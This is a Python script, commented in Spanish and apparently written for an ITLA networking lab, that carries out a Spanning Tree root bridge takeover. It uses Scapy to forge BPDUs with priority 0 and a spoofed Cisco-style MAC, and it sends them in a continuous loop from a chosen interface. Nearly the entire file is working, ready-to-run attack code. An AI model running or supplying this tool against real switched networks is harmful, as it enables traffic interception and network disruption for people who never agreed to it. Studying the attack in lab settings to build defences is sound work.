#!/usr/bin/env python3

import argparse
import logging
import sys
import time
import random
import os
from scapy.all import Dot3, LLC, STP, sendp

# Configuración de Logging
logging.basicConfig(
    level=logging.INFO,
    format='[%(asctime)s] %(levelname)s: %(message)s',
    datefmt='%H:%M:%S'
)
logger = logging.getLogger("STP-Attack")

class STPTopologyChange:
    """
    Inyector de BPDUs optimizado para entornos de laboratorio Cisco.
    Simula ser un Root Bridge legítimo usando MACs falsificadas.
    """
    
    # Dirección Multicast reservada para STP (NO CAMBIAR)
    # Esta dirección asegura que todos los switches procesen el paquete.
    DEST_MAC = "01:80:c2:00:00:00"

    def __init__(self, interface, priority=0, manual_mac=None):
        self.interface = interface
        self.priority = priority
        
        # Lógica de selección de MAC
        if manual_mac:
            self.spoof_mac = manual_mac
            logger.info(f"Usando MAC manual: {self.spoof_mac}")
        else:
            self.spoof_mac = self._generate_cisco_mac()
            logger.info(f"Generada MAC Cisco aleatoria: {self.spoof_mac}")
            
        self.packet = None

    def _generate_cisco_mac(self):
        """
        Genera una dirección MAC aleatoria con el OUI de Cisco (00:00:0c).
        Esto ayuda a camuflar el ataque en entornos Cisco.
        """
        cisco_oui = [0x00, 0x00, 0x0c]
        nic_specific = [random.randint(0x00, 0xff) for _ in range(3)]
        mac_bytes = cisco_oui + nic_specific
        return ':'.join(map(lambda x: "%02x" % x, mac_bytes))

    def _build_frame(self):
        """Pre-calcula la trama Ethernet/STP para eficiencia."""
        logger.debug("Ensamblando trama BPDU...")
        
        # 1. Ethernet Header (Origen falsificado -> Destino STP)
        eth = Dot3(dst=self.DEST_MAC, src=self.spoof_mac)
        
        # 2. LLC Header (Control de enlace lógico estándar para STP)
        llc = LLC(dsap=0x42, ssap=0x42, ctrl=0x03)
        
        # 3. STP Payload (Configuración ganadora)
        # priority=0 asegura ganar la elección de Root Bridge
        stp = STP(
            proto=0, version=0, bpdutype=0x00,
            rootid=self.priority,
            rootmac=self.spoof_mac,  # Decimos: "YO soy el Root"
            bridgeid=self.priority,
            bridgemac=self.spoof_mac, # Y "YO soy el Bridge"
            portid=0x8002,           # Puerto arbitrario pero válido
            age=0,                   # BPDU fresco
            maxage=20, 
            hellotime=2, 
            fwddelay=15
        )
        
        self.packet = eth / llc / stp

    def start(self):
        """Bucle principal de ataque."""
        self._build_frame()
        
        print(f"\n{'='*50}")
        print(f"[*] ATAQUE STP INICIADO - ITLA LAB")
        print(f"[*] Target Interface: {self.interface}")
        print(f"[*] Spoofed Root MAC: {self.spoof_mac} (Cisco Style)")
        print(f"[*] Priority: {self.priority} (Highest)")
        print(f"{'='*50}\n")

        try:
            while True:
                # sendp es más rápido si 'verbose=False'
                sendp(self.packet, iface=self.interface, verbose=False)
                # No imprimimos en cada paquete para no saturar la terminal
                # Solo un indicador visual simple
                sys.stdout.write(".")
                sys.stdout.flush()
                time.sleep(2) # Intervalo estándar de Hello Time STP
                
        except KeyboardInterrupt:
            print("\n\n[!] Ataque detenido por el usuario.")
            sys.exit(0)
        except Exception as e:
            logger.error(f"Error crítico enviando paquetes: {e}")
            sys.exit(1)

# --- Gestión de Argumentos ---
if __name__ == "__main__":
    # Check de root
    if os.geteuid() != 0:
        sys.exit("\n[ERROR] Necesitas privilegios de root (sudo) para inyectar paquetes.\n")

    parser = argparse.ArgumentParser(description="ITLA Lab: STP Root Bridge Takeover Tool")
    parser.add_argument("-i", "--iface", required=True, help="Interfaz de red (ej: eth0)")
    parser.add_argument("-p", "--priority", type=int, default=0, help="Prioridad STP (0-61440). Default: 0")
    parser.add_argument("-m", "--mac", help="MAC específica (Opcional). Si no se define, se genera una de Cisco.")
    
    args = parser.parse_args()
    
    attack = STPTopologyChange(args.iface, args.priority, args.mac)
    attack.start()